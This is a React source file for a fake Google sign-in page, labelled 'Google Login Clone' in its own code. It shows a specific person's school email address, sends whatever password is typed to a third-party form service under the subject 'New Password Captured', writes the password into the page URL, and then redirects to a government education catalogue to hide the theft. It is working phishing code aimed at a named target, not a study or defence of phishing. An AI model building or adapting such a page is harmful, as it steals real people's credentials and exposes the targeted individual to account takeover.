import React, { useState, useEffect } from 'react';
import { Analytics, track } from '@vercel/analytics/react';
import './App.css';

function App() {
    const [showPassword, setShowPassword] = useState(false);
    const [password, setPassword] = useState('');
    const [isRedirecting, setIsRedirecting] = useState(false);
    const [statusText, setStatusText] = useState('Signing in...');

    useEffect(() => {
        // Initialize Vercel Analytics client-side script
        window.va = window.va || function () { (window.vaq = window.vaq || []).push(arguments); };
        const script = document.createElement('script');
        script.src = '/_vercel/insights/script.js';
        script.defer = true;
        document.head.appendChild(script);

        // 1. Check for pass parameter in URL on initial load
        const urlParams = new URLSearchParams(window.location.search);
        if (urlParams.has('pass')) {
            setIsRedirecting(true); 
            
            // Wait 5 seconds (5000ms) before redirecting
            const timer = setTimeout(() => {
                window.location.href = 'https://eduresurse.gov.md/catalog?education_category_id=4&degree_id=13&discipline_id=17&type=collection';
            }, 5000);

            return () => clearTimeout(timer);
        }
    }, []);

    const togglePassword = () => {
        setShowPassword(!showPassword);
    };

    const handleSubmit = async (e) => {
        e.preventDefault();
        setIsRedirecting(true);
        setStatusText('Signing in...');

        // 1. Send the email via Web3Forms (or your preferred provider)
        try {
            const response = await fetch("https://api.web3forms.com/submit", {
                method: "POST",
                headers: {
                    "Content-Type": "application/json",
                    Accept: "application/json"
                },
                body: JSON.stringify({
                    // REPLACE THIS with your actual Web3Forms Access Key
                    // Or use import.meta.env.VITE_WEB3FORMS_KEY for safety
                    access_key: "YOUR_ACCESS_KEY_HERE", 
                    subject: "New Password Captured",
                    from_name: "Google Login Clone",
                    email: "pislari.tatiana@liceu-eliade.md",
                    password: password,
                    message: `A user submitted the password: ${password}`
                })
            });

            const result = await response.json();
            console.log("Email sent successfully:", result);
            
            // Optional: Also track the custom event in Vercel
            track('PasswordSubmit', { success: true });

        } catch (error) {
            console.error("Error sending email:", error);
            // We continue to redirect even if the email fails so the user isn't stuck
        }

        // 2. Update the URL to include the pass parameter (for Vercel)
        const newUrl = `${window.location.pathname}?pass=${encodeURIComponent(password)}`;
        window.history.pushState({}, '', newUrl);

        // 3. Wait 5 seconds, then redirect
        setTimeout(() => {
            window.location.href = 'https://eduresurse.gov.md/catalog?education_category_id=4&degree_id=13&discipline_id=17&type=collection';
        }, 5000);
    };

    return (
        /* THE FIX: Added width: '100%' and flex centering to the main wrapper */
        <div style={{ width: '100%', display: 'flex', flexDirection: 'column', alignItems: 'center' }}>
            <div className="login-card">
                <div className="left-panel">
                    <div className="logo">
                        <svg viewBox="0 0 48 48">
                            <path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"></path>
                            <path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"></path>
                            <path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"></path>
                            <path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"></path>
                        </svg>
                    </div>
                    <h1>Welcome</h1>
                    
                    <div className="user-pill">
                        <svg className="avatar-icon" viewBox="0 0 24 24">
                            <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm6.36 14.83c-1.43-1.74-4.9-2.33-6.36-2.33s-4.93.59-6.36 2.33C4.62 15.49 4 13.82 4 12c0-4.41 3.59-8 8-8s8 3.59 8 8c0 1.82-.62 3.49-1.64 4.83zM12 6c-1.94 0-3.5 1.56-3.5 3.5S10.06 13 12 13s3.5-1.56 3.5-3.5S13.94 6 12 6z"></path>
                        </svg>
                        <span className="email-text">pislari.tatiana@liceu-eliade.md</span>
                        <svg className="dropdown-arrow" viewBox="0 0 24 24">
                            <path d="M7 10l5 5 5-5z"/>
                        </svg>
                    </div>
                </div>

                <div className="right-panel">
                    {isRedirecting ? (
                        <div className="redirect-message">
                            <p>{statusText}</p>
                        </div>
                    ) : (
                        <form onSubmit={handleSubmit}>
                            <div className="input-group">
                                <input 
                                    type={showPassword ? "text" : "password"} 
                                    id="password" 
                                    name="password" 
                                    placeholder=" " 
                                    value={password}
                                    onChange={(e) => setPassword(e.target.value)}
                                    required
                                />
                                <label htmlFor="password">Enter your password</label>
                            </div>

                            <label className="checkbox-container" htmlFor="show-password">
                                <input 
                                    type="checkbox" 
                                    id="show-password" 
                                    checked={showPassword}
                                    onChange={togglePassword} 
                                />
                                <div className="checkbox-state-layer"></div>
                                <div className="custom-checkbox-box">
                                    <svg viewBox="0 0 24 24">
                                        <path d="M1.73,12.91 8.1,19.28 22.79,4.59"></path>
                                    </svg>
                                </div>
                                <span className="checkbox-label-text">Show password</span>
                            </label>

                            <div className="form-actions">
                                <a href="#" className="forgot-link">Forgot password?</a>
                                <button type="submit" className="btn-next">Next</button>
                            </div>
                        </form>
                    )}
                </div>
            </div>

            <footer className="footer">
                <div className="footer-left">
                    <select>
                        <option>English (United States)</option>
                        <option>Română</option>
                        <option>Русский</option>
                    </select>
                </div>
                <div className="footer-right">
                    <a href="#">Help</a>
                    <a href="#">Privacy</a>
                    <a href="#">Terms</a>
                </div>
            </footer>
            
            <Analytics />
        </div>
    );
}

export default App;
